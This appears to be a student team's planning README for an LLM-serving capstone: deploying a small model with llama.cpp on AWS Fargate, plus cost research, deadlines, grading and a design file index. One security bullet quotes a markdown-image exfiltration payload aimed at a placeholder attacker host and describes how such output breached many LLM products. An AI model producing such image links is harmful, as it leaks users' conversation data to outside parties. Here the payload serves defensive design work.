# INFO7375 Final Project — "Design Claude"

**Status as of 2026-12-09: UNBLOCKED.** The Week 12 lecture and the professor's announcement
answered the open question. This file is now the plan, not the holding pattern.

> **Two things that moved on 2026-12-09.**
> **(1) Submit = present.** There is one system, not a safe submission plus a showy deck:
> **D3 + D23** — the class stack, plus limiter / bounded queue / output budget, plus cache and
> event tail, plus our own SPA, plus a second smaller model behind a Strategy router.
> **(2) AWS gave Lambda a GPU on 18 Nov 2026**, including **fractional L4 slices from 3 GB**.
> That invalidates "you cannot buy a tenth of a GPU" — see the correction in
> `design/03_the-unit-argument.md`, which is now a better slide than the original claim.
>
> **(3) Added later the same day, after seven research agents read primary sources:** the engine
> question is **closed** — llama.cpp survives by elimination, not by default. And two assumptions
> the design rested on turned out to be wrong: **aggregate throughput is not fixed on CPU** (it
> rises sub-linearly to a roofline), and **Qwen3.5-2B is a hybrid linear-attention model** whose
> KV arithmetic is nothing like a dense 2B's. Both corrections are in place; both make better
> slides than the originals.
>
> ⚠ **Action with a lead time:** the EC2 quota `Running On-Demand G and VT instances` defaults to
> **0 vCPUs**. No GPU path — not even the 15-minute benchmark run — deploys until an increase is
> approved. **Request it now.**
>
> ⚠️ **There are TWO buckets and raising the wrong one is the most common self-inflicted failure
> in this workflow.** The unit is **vCPUs, not instances**, and AWS publishes **no approval SLA**.
>
> ```
> aws service-quotas request-service-quota-increase --service-code ec2 --quota-code L-DB2E81BA --desired-value 8 --region us-east-1
> aws service-quotas request-service-quota-increase --service-code ec2 --quota-code L-3819A6DF --desired-value 8 --region us-east-1
> ```
>
> `L-DB2E81BA` = Running On-Demand G and VT instances (default **0**)
> `L-3819A6DF` = All G and VT **Spot** Instance Requests (default **0**)

---

> ### 🔭 Later on 2026-12-09 — scope reopened, deliberately
>
> **Mode is exploration, not selection, until the professor or TA confirms requirements.** The
> goal is to have every viable design worked out and costed *before* requirements land, so
> building starts the same day they do. `design/00_design-catalogue.md` **Part 8** holds the open
> tracks; nothing in Parts 1–7 is being deleted.
>
> **A constraint was loosened:** *"the class stack means the things we have learned in this
> course, not that exact stack."* The `stack.py` check is for **commonalities with the course
> foundation** — pools, queues, caches, patterns — **not literal resemblance.** Every ranking
> written before this point over-weighted literal resemblance, which is what kept **ECS on EC2**
> and the whole GPU family out of contention. **Those rankings are provisional.**
>
> ### ✅ All four research tracks landed, 2026-12-09. Two corrections first.
>
> ❌ **"g6f.xlarge is only 1.20× the CPU baseline" was wrong — it is 1.50×.** That comparison used
> **$0.1975/hr, the x86 Fargate rate**, while our design is **Graviton/ARM64**, which AWS prices
> 20% lower (**$0.1580/hr**). **Every GPU multiplier previously quoted was understated by 25%.**
> Corrected table in `design/00_design-catalogue.md` D26.
>
> ❌ **The quota command above was incomplete** — On-Demand and Spot are separate buckets. Fixed.
>
> **🔬 Fractional GPU — closed, and the answer argues against it.** A 1/8 L4 slice does *not* get
> 1/8 of the bandwidth: it gets **100% of ~300 GB/s while scheduled, 0% while not**. But **AWS does
> not publish which vGPU scheduler they configure** — best-effort gives ~73 tok/s, fixed-share
> gives **~9 tok/s, below our 11 tok/s CPU baseline at 1.5× the price**. An **8× spread on an
> undocumented setting**, and **CUDA profiling is disabled on vGPU**, which for a capstone premised
> on *measured* capacity engineering is near-disqualifying.
>
> **⭐ A bigger model IS reachable — the lever is RAM, not a GPU and not a bigger dense model.**
> Fargate allows **8–30 GiB at 4 vCPU**, memory is billed separately and cheaply, and llama.cpp's
> CPU MoE path is a **true sparse gather** (**8.3× measured** over a dense model at the same
> footprint, and it keeps the ARM fast path). **Going from 8 GiB to 24 GiB costs 2.8 cents more per
> demo** and unlocks a **35B-total / 3B-active** model at ~8.6 tok/s against the 2B's 11.
>
> **🚨 The agent features carry one number that dominates the load test.** llama.cpp mixes prefill
> and decode in the same forward pass, so at the default `-b 2048` **one 2-page upload takes every
> other user's inter-token gap from 0.21 s to ~21 s — a 101× tail blow-up.** `-b 256` cuts it to
> 2.8 s. A PDF page measures **1,013 tokens**, so a slot holds **1.1 pages** — naive upload is
> viable at exactly one page, and **full RAG is not worth building this week.**
>
> **🔒 The markdown renderer is the highest-risk feature, above upload and search.** **19 shipped
> products** breached through `![](https://attacker/?d=…)`; **every vendor's fix was an allowlist
> and every allowlist was bypassed.** The only fix that held is GitHub's — stop rendering remote
> images — which is also what **OWASP LLM10:2026** now says, and it is ~30 minutes of work.
>
> **✅ Cold start is settled and is a non-problem.** ~45–85 s, once, at `cdk deploy`. The ALB
> never routes to a task that has not passed a health check, so **no user and no Artillery run
> ever sees it**. A warm task costs $0.158/hr; the graded test costs ~$0.04. Full phase-by-phase
> research in `design/research/cold-start-fargate.md`.
>
> 🚨 **Two real traps it did surface, neither about cold start.** CDK defaults
> `healthCheckGracePeriod` to **60 s**, shorter than our cold start → kill-and-replace loop that
> reads as a broken deploy. And the **ALB idle timeout defaults to 60 s** → long generations
> become 504s that look like instability in the load test. Both already fixed in the design.

---

## The answer

> **A local SLM.** `Qwen3.5-2B`, Q4_K_M GGUF, served by **llama.cpp `llama-server` on CPU** in
> **ECS Fargate**, behind a **FastAPI gateway**, deployed with **AWS CDK**.

Not Bedrock. Not a GPU. The professor **supplies the working core** (`capstone-llm-serving`), and
**we design everything around it.** See `design/01_the-brief.md`.

## Two hard dates

| When | What |
|---|---|
| **Thu 11 Dec** (2 days) | SLM running **natively** (not dockerized) → wrapped in **Docker** → **deployed to AWS** and tested. All three stages. |
| **Thu 17 Dec** | **Final presentation.** 12 min present + 3 min Q&A. Deployed and healthy **before arriving** — TAs load-test it live with Artillery. |

## How it is graded

- **50% TA** — objective. Artillery load test against our gateway after we present; the result goes
  to Claude for grading. **`stack.py` also goes to Claude**, checked for commonalities with the
  class stack (i.e. prove we used the course foundation, not an AI-invented architecture).
- **50% peer vote** — subjective. **The presentation has to look good.**

Deliverables: 15-minute presentation (slides may double as the report), source code, deployed stack.
Pairs. CPU is fine. ~30 minutes of uptime ≈ 50 cents, then `cdk destroy`.

**The professor's warning, taken seriously:** *"The more features you add, the more bonus points,
but also the more chances something goes wrong... Don't design too many implementations, just the
basic and anymore you fancy."*

---

## What changed in our earlier thinking

| Earlier assumption | Reality |
|---|---|
| vLLM / SGLang, PagedAttention, KV blocks | **llama.cpp**, fixed `--parallel N` **slots**, `--ctx-size` split across them |
| "a request occupies blocks, not a slot" | **wrong for this runtime** — one request holds one slot for its whole generation. See the correction box in `design/research/serving-mechanics.md` |
| prefix-affine routing, spill thresholds | **out of scope** — one inference task |
| three-way architecture split | **over-engineered** for this brief |
| we choose the architecture | the core is **given**; we design the ring around it |

What survives intact: Little's Law as the governing formula, tokens-not-requests as the limiting
unit, TTFT over p99 total latency, the security posture, and the industry research for the slides.

---

## Files

Reorganised 2026-12-09 — one file per job, research moved down a level, superseded notes archived.
**Every design now lives in `00_design-catalogue.md` and nowhere else**; the research files were
trimmed of their duplicate design listings and keep only what exists nowhere else.

### Start here

| | | lines |
|---|---|---|
| **`design/00_design-catalogue.md`** | **all 25 designs, D1-D25, each with a Mermaid diagram.** Seven parts: CPU containers · gate and edge · stream-breakers · GPU · the class sweep · **the serverless substrates, properly** · **the hybrids**. Plus the five axes, a `UI:` line per design, the three-property matrix (zero / GPU / stream — pick two), the master comparison, **the one-system plan**, what it is waiting on, and the old-label mapping | 1002 |

### The current plan — read in order

| | | lines |
|---|---|---|
| `design/01_the-brief.md` | the announcement, the reference stack anatomy, the two deadlines, what is given vs what we build | 166 |
| `design/02_cost-model.md` | **all costing in one place** — unit rates, per-design demo cost, $/token, the five findings, what still has to be measured | 150 |
| `design/03_the-unit-argument.md` | **the presentation spine** — "the obvious unit is the wrong unit", three times over | 141 |
| `design/04_decisions.md` | model, engine and GPU as one coupled decision; **what to ask the TA** | 191 |
| `design/05_what-to-build.md` | the scoped build plan and the timeline to 17 Dec — **now four must-haves, the UI is one of them** | 490 |

### Still fully applicable from the pre-announcement work

| | | lines |
|---|---|---|
| `design/06_security.md` | logs-are-the-breach, tenant isolation, prompt injection | 116 |
| `design/07_the-hard-parts.md` | conversation-as-a-tree, streaming outliving HTTP | 140 |
| `design/08_course-mapping.md` | week → component, and the rejected alternatives. Needs a pass against the final scope |

### The UI and cold start — added 2026-12-09

| | | lines |
|---|---|---|
| **`design/09_the-ui.md`** | **the UI is compulsory, so it is architecture** — what a chat UI demands of the backend, why the Stop button is the most important feature in the project, the reading-speed number that should drive capacity planning, build-vs-adopt, and the feature list ranked by gain ÷ risk | 227 |
| **`design/10_cold-start.md`** | where cold start actually comes from (the weights, not the container), Lambda SnapStart on container images, serverless-GPU snapshot numbers, and **the cold start that will really hurt us — D3 scaling out mid-load-test** | 154 |

### The combination space

| | | lines |
|---|---|---|
| **`design/11_combinations.md`** | **the space the 25 designs were sampled from** — 13 axes, the 10 constraint rules that prune 86 million combinations down to a dozen, a **swap table** ("use X instead of Y → Δcost, Δperf, Δrisk, what breaks"), a decision tree, and **five combinations the catalogue does not name** | 323 |

### ⭐ THE DECISION — added 2026-12-11

| | | lines |
|---|---|---|
| ⭐ **`design/13_final-design.md`** | **the final design, decided.** GPU-only: `g6.xlarge` (L4) · vLLM v0.35.0 · **Qwen3-14B-AWQ** · synchronous two-tier + event tail, **autoscaled on both tiers**. 6 Mermaid diagrams. The **45 s vs 6 min scale-out asymmetry** that makes admission control the thesis; the GPU-vs-GPU table and the **A10G FP8 trap**; why the **whole Qwen3.5 family is wrong for vLLM** (#37121, 7× KV over-estimation); the **free S3 Gateway Endpoint** that removes $0.82/cold-start of NAT charges; the corrected **Lambda/SSE** position and API Gateway's 29 s ceiling; the **cache hazard** that would void the load test; and 11 things explicitly **not yet verified** | 526 |

### What we were given — added 2026-12-10

| | | lines |
|---|---|---|
| ⭐ **`design/12_given-material-and-requirements.md`** | **start here.** Everything the professor shipped across both drops (8 and 10 Dec) in one file, with Mermaid diagrams: the architecture, the request path, every SPEC knob, the real `llama-server` command line, the gaps that *are* the assignment, the **CPU lottery** (identical stack, 1.7x spread in parallel throughput), the Artillery configs and where their numbers disagree, Break scenarios A–F, and the **graded requirements with the six numbers to bring on 17 Dec** | 541 |

### `design/research/` — the working-out

Sources and reasoning, kept whole. The catalogue is canonical for **designs**; `02_cost-model.md`
is canonical for **costs**.

| | |
|---|---|
| **`inference-engines.md`** | ⭐ **the engine axis, done properly** — nine engines against primary sources, one survivor. Intel archived *both* its CPU LLM stacks in 2026; vLLM has no quantized ARM path; ONNX Runtime GenAI has no server at all. **The elimination is the slide** |
| **`concurrency-and-batching.md`** | ⭐ **how many simultaneous users, and what actually raises it** — measured batch curves, the 4-vCPU roofline, llama-server's unbounded queue (no 429, ever), and why speculative decoding is rejected with numbers |
| **`model-and-quantization.md`** | ⭐ **Qwen3.5-2B is a hybrid** — only 6 of 24 layers carry KV. The Q4_K_M decision, KV quantization as a *negative* result, the tied-embedding trap, and the 5-minute Graviton-generation probe worth up to 2x |
| `serving-mechanics.md` | how LLM serving actually works — llama.cpp slots vs vLLM PagedAttention, prefill/decode, prefix caching. **Has a correction box at the top** |
| `engines-and-models.md` | the physics that filters candidates, the engine comparison, **Fargate-has-no-GPU**, the model table |
| `class-weeks-as-building-blocks.md` | each class week re-read as an architectural building block |
| `aws-services.md` | beyond the syllabus — WAF, Valkey serverless, Service Connect (rejected), SOCI |
| `production-patterns.md` | serverless GPU, LiteLLM, LangGraph verdict, semantic-cache evidence, chat storage |
| `industry-reference.md` | what the big providers publish vs folklore, with a confidence key |
| **`ingress-and-streaming.md`** | **how the token stream reaches the browser** — "ALB buffers" is Lambda targets only; API Gateway REST vs HTTP; Function URLs can't stream in a VPC; the real CloudFront traps |
| **`scaling-and-observability.md`** | **ALB Target Optimizer**, AWS's own worker-based-server guidance, why autoscaling can't help inside the test, health checks, and the 429-vs-504 chart |
| **`state-and-storage.md`** | **one DynamoDB table does all five state jobs**; atomic quota decrements; why TTL doesn't expire a cache; what `resumable-stream` actually does |

### `design/archive/` — superseded, do not plan from these

Pre-announcement notes written when the brief was still guesswork. Cross-references inside them use
the old numbering and are deliberately not repaired. Still useful for the rejected-alternatives
tables. See `design/archive/README.md`.

---

**Open:** whether the **inference engine** is also our choice. Asked; see `design/04_decisions.md`
§6. **Nothing in the plan depends on the answer** — and as of 2026-12-09 that is no longer an
assertion: nine engines were checked against primary sources and llama.cpp is the only one that
can serve a quantized model over a streaming OpenAI-compatible API on 4 vCPU.
See `design/research/inference-engines.md`.

**Also closed 2026-12-09:** *can a Lambda GPU function stream tokens?* **No.** AWS's docs are
explicit — Managed Instances support Event Functions only, so responses return whole and TTFT is
not observable through an invoke. **D24 is the closing slide, not a design.**
